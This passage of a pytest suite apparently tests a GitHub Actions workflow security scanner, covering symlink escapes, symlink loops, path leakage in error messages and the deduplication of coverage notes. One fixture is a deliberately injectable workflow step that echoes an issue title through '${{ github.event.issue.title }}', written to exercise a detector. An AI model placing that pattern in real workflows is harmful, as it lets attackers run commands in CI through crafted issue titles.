         "--gh-impostor", "off"],
        capture_output=True, text=True,
    )

    assert result.returncode == 1, (
        "a symlinked workflows directory with no in-scope files was "
        "reported as a clean scan"
    )
    assert result.stdout.strip() == "", "a refused scan must emit no findings"
    assert "no workflow files found" in result.stderr, (
        "must refuse via the zero-workflows CoverageError, not crash: "
        f"{result.stderr!r}"
    )
    assert "outside-workflows" not in result.stderr, (
        "the refusal must not disclose the external directory's path"
    )


def test_symlink_loop_is_skipped_not_a_crash(tmp_path: Path) -> None:
    """A committed symlink LOOP (`a.yml -> b.yml -> a.yml`) makes
    `Path.resolve()` raise `RuntimeError` rather than return a path.
    Unguarded, that is an attacker-committed crash: one cyclic pair takes the
    whole scan down (an uncaught traceback, exit 1) instead of being excluded
    like any other untrustworthy entry. It must degrade to a coverage gap on
    the looping files while a genuine sibling workflow still scans."""
    _write_workflow(
        tmp_path, "legit.yml",
        "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n"
        "    steps:\n      - run: echo hi\n",
    )
    wf_dir = tmp_path / ".github" / "workflows"
    (wf_dir / "b.yml").symlink_to(wf_dir / "a.yml")
    (wf_dir / "a.yml").symlink_to(wf_dir / "b.yml")

    data = _scan_dir(tmp_path)

    assert data["scanned_workflows"] == 1, "the looping pair was not skipped"
    notes = data["scan_incomplete"]
    assert any(n["workflow_file"].endswith("a.yml") for n in notes)
    assert any(n["workflow_file"].endswith("b.yml") for n in notes)
    assert all("loop" in n["reason"] for n in notes if n["workflow_file"]
               in {".github/workflows/a.yml", ".github/workflows/b.yml"})


def test_symlinked_workflows_directory_does_not_bypass_containment(
    tmp_path: Path,
) -> None:
    """Same symlinked-directory shape as the refusal test above, unit-tested
    directly against `discover_workflow_files` so the exclusion is observable
    per-file rather than folded into a whole-repo refusal (every file a
    symlinked `.github/workflows/` resolves to is equally out of scope, so
    there's no way to also have a genuinely in-repo file alongside it — see
    the sibling refusal test for why the end-to-end shape is a `CoverageError`
    instead)."""
    scan._DROPPED_MATCHES.clear()
    outside = tmp_path.parent / (tmp_path.name + "-outside-workflows")
    outside.mkdir()
    (outside / "evil.yml").write_text(
        "on: push\njobs:\n  b:\n    runs-on: x\n", encoding="utf-8")
    (tmp_path / ".github").mkdir()
    (tmp_path / ".github" / "workflows").symlink_to(outside)

    discovered = scan.discover_workflow_files(
        tmp_path, [".github/workflows/*.yml"])

    assert discovered == [], (
        "the symlinked workflows directory's contents were admitted despite "
        "resolving outside .github/workflows/"
    )
    notes = [d for d in scan._DROPPED_MATCHES if d["kind"] == scan._KIND_FILE_NOT_READ]
    expected_file = str(tmp_path / ".github" / "workflows" / "evil.yml")
    # An exact match, not `.endswith("evil.yml")`: the resolved target
    # (`<external-dir>/evil.yml`) also ends with that name, so `endswith`
    # would stay green even if a future change recorded the escaped target
    # instead of the symlink's own in-repo path — exactly the leak this
    # check exists to catch.
    assert any(n["file"] == expected_file for n in notes), (
        f"expected a dropped match recorded at {expected_file!r}, got "
        f"{[n['file'] for n in notes]!r}"
    )
    assert not any("outside-workflows" in n["reason"] for n in notes), (
        "the coverage note must not disclose the external directory's path"
    )
    scan._DROPPED_MATCHES.clear()


def test_symlinked_workflow_inside_the_directory_is_read_normally(
    tmp_path: Path,
) -> None:
    """A symlink whose target is still inside `.github/workflows/` is a
    same-scope alias, not an escape — it must be discovered and scanned like
    any other workflow file, not treated as suspicious merely for being a
    symlink.

    `real.yml` and `alias.yml` resolve to the same on-disk file, so they
    collapse to one entry in `discover_workflow_files`'s de-duplicating
    set — a pre-existing property of that dedup, not of the symlink-scope
    check under test here. `affected_files` glob matching (each catalog
    pattern's `.yml`/`.yaml` scope) runs against the RESOLVED path, so the
    target also needs a `.yml` name for the detector to fire on it at all —
    hence two `.yml` files rather than a same-scope symlink to an
    arbitrarily-named body.
    """
    _write_workflow(
        tmp_path, "real.yml",
        "on:\n  issues:\n    types: [opened]\n"
        "jobs:\n  b:\n    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo '${{ github.event.issue.title }}'\n",
    )
    wf_dir = tmp_path / ".github" / "workflows"
    (wf_dir / "alias.yml").symlink_to(wf_dir / "real.yml")

    data = _scan_dir(tmp_path)

    assert data["scanned_workflows"] == 1
    assert not data["coverage_notes"]
    assert not data["scan_incomplete"]
    assert any(
        f["pattern"] == "P14.10" and f["workflow_file"].endswith("real.yml")
        for f in data["findings"]
    ), "the in-scope symlink's target was not read"


def test_dangling_symlinked_workflow_is_skipped_with_a_coverage_note(
    tmp_path: Path,
) -> None:
    """A symlink whose target does not exist must not vanish silently from
    the scan the way it silently vanishes from a plain directory listing —
    it is recorded as a coverage gap like any other unreadable workflow."""
    _write_workflow(
        tmp_path, "legit.yml",
        "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n"
        "    steps:\n      - run: echo hi\n",
    )
    wf_dir = tmp_path / ".github" / "workflows"
    (wf_dir / "broken.yml").symlink_to(wf_dir / "does-not-exist.yml")

    data = _scan_dir(tmp_path)

    assert data["scanned_workflows"] == 1
    notes = data["scan_incomplete"]
    assert any(n["workflow_file"].endswith("broken.yml") for n in notes)
    assert any("does not exist" in n["reason"] for n in notes)


def test_undiscovered_workflows_excludes_recorded_symlink_skips(
    tmp_path: Path,
) -> None:
    """A name `discover_workflow_files` already logged as a dropped,
    out-of-scope symlink must not also be reported as undiscovered — that
    would force a `CoverageError` (scan refuses to run) on the exact repo
    this fix is meant to let scan cleanly, with a note instead of a crash."""
    scan._DROPPED_MATCHES.clear()
    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "legit.yml").write_text(
        "on: push\njobs:\n  b:\n    runs-on: x\n", encoding="utf-8")
    secret = tmp_path.parent / "outside.yml"
    secret.write_text("on: push\n", encoding="utf-8")
    (wf_dir / "evil.yml").symlink_to(secret)

    discovered = scan.discover_workflow_files(
        tmp_path, [".github/workflows/*.yml"])
    missed = scan._undiscovered_workflows(tmp_path, discovered)

    assert missed == [], f"symlink skip re-flagged as undiscovered: {missed}"
    scan._DROPPED_MATCHES.clear()


def test_undiscovered_workflows_still_catches_a_genuine_miss(
    tmp_path: Path,
) -> None:
    """The exclusion added for recorded symlink skips must not blunt the
    tripwire for an actual broken-discovery bug: a real file that discovery
    silently dropped, with nothing recorded for it, must still be reported."""
    scan._DROPPED_MATCHES.clear()
    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    (wf_dir / "missed.yml").write_text(
        "on: push\njobs:\n  b:\n    runs-on: x\n", encoding="utf-8")

    missed = scan._undiscovered_workflows(tmp_path, discovered=[])

    assert missed == ["missed.yml"]


# ---------------------------------------------------------------------------
# Coverage-gap dedupe (issue #36)
# ---------------------------------------------------------------------------
#
# `scan()` fans `_DROPPED_MATCHES` out into three findings-JSON lists —
# `dropped_matches`, `coverage_notes`, `suppressed_findings` — and collapses
# exact repeats on the way (`if entry not in bucket`). Repeats are ordinary:
# several detectors record the same (file, reason) pair once per match, so a
# file with two matching steps queues the identical entry twice. Without the
# collapse the report's incomplete-coverage blockquote prints that file's line
# twice, which reads as two distinct gaps in one file.
#
# Nothing else in the suite exercises a repeated entry, so deleting the
# membership test leaves every test green — the class of safety code that has
# to be red-proved explicitly. These tests pin it at the scan seam, where the
# dedupe actually lives (report.py renders the lists verbatim).


class _NoClearList(list):
    """A list whose ``clear()`` is inert.

    ``scan()`` opens by clearing ``_DROPPED_MATCHES``, so entries seeded before
    the call would be wiped before the bucketing loop that is under test ever
    runs. Swapping the module global for this subclass lets a seeded queue
    survive into that loop without reaching into scan()'s body.
    """

    def clear(self) -> None:  # noqa: D102 - deliberately does nothing
        return


def _bucket_gaps(tmp_path: Path, monkeypatch, queue: list[dict]) -> dict:
    """Scan a benign repo with `queue` standing in for `_DROPPED_MATCHES`."""
    _write_workflow(
        tmp_path, "ok.yml",
        "on: push\n"
        "permissions: {}\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo hi\n",
    )
    monkeypatch.setattr(scan, "_DROPPED_MATCHES", _NoClearList(queue))
    catalog = scan.load_catalog(
        _SKILL_DIR / "references" / "security-patterns.md")
    return scan.scan(catalog, tmp_path, gh_impostor=False)


def _gap(file_path: Path, reason: str, kind: str) -> dict:
    return {"file": str(file_path), "reason": reason, "kind": kind}


def test_repeated_coverage_gap_entries_collapse_per_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The same (file, reason) queued three times lists that file ONCE."""
    wf = tmp_path / ".github" / "workflows" / "ok.yml"
    reason = "P14.24: jobs.build could not be located in the raw file"
    result = _bucket_gaps(tmp_path, monkeypatch, [
        _gap(wf, reason, scan._KIND_UNANCHORED),
        _gap(wf, reason, scan._KIND_UNANCHORED),
        _gap(wf, reason, scan._KIND_UNANCHORED),
    ])
    assert result["dropped_matches"] == [
        {"workflow_file": ".github/workflows/ok.yml", "reason": reason}
    ], "a repeated coverage-gap entry was rendered more than once"


def test_dedupe_keeps_distinct_reasons_for_the_same_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Teeth check: the collapse is on the whole entry, not on the filename.

    One file CAN have two genuinely different gaps, and suppressing the second
    would hide one. Order is the queue's, so the report reads in scan order.
    """
    wf = tmp_path / ".github" / "workflows" / "ok.yml"
    first = "P14.24: jobs.build could not be located in the raw file"
    second = "P14.25: jobs.build install line could not be located"
    result = _bucket_gaps(tmp_path, monkeypatch, [
        _gap(wf, first, scan._KIND_UNANCHORED),
        _gap(wf, second, scan._KIND_UNANCHORED),
        _gap(wf, first, scan._KIND_UNANCHORED),
    ])
    assert [e["reason"] for e in result["dropped_matches"]] == [first, second]


def test_dedupe_applies_to_every_gap_bucket(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """`coverage_notes` and `suppressed_findings` are separate lists fed by the
    same loop; a dedupe that only covered `dropped_matches` would leave the
    duplicate blockquote line the other two render."""
    wf = tmp_path / ".github" / "workflows" / "ok.yml"
    note = "P14.24: jobs.build: working-directory is computed"
    supp = "P14.12: pin suppressed by a local action reference"
    result = _bucket_gaps(tmp_path, monkeypatch, [
        _gap(wf, note, scan._KIND_NOT_SCANNED),
        _gap(wf, note, scan._KIND_NOT_SCANNED),
        _gap(wf, supp, scan._KIND_SUPPRESSED),
        _gap(wf, supp, scan._KIND_SUPPRESSED),
    ])
    assert [e["reason"] for e in result["coverage_notes"]] == [note]
    assert [e["reason"] for e in result["suppressed_findings"]] == [supp]


def test_dedupe_is_scoped_per_bucket_not_across_buckets(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Teeth check: the same (file, reason) can legitimately land in TWO
    buckets when it arrives under two different `kind`s — that is not a
    duplicate, since `kind` is not part of the dedupe key `entry`. A dedupe
    that (wrongly) checked membership across all three buckets combined,
    instead of within each bucket, would drop the second occurrence here and
    still pass every other test in this file, because none of them queue the
    identical reason under two different kinds.
    """
    wf = tmp_path / ".github" / "workflows" / "ok.yml"
    reason = "P14.24: jobs.build could not be located in the raw file"
    result = _bucket_gaps(tmp_path, monkeypatch, [
        _gap(wf, reason, scan._KIND_UNANCHORED),
        _gap(wf, reason, scan._KIND_NOT_SCANNED),
    ])
    assert [e["reason"] for e in result["dropped_matches"]] == [reason]
    assert [e["reason"] for e in result["coverage_notes"]] == [reason]
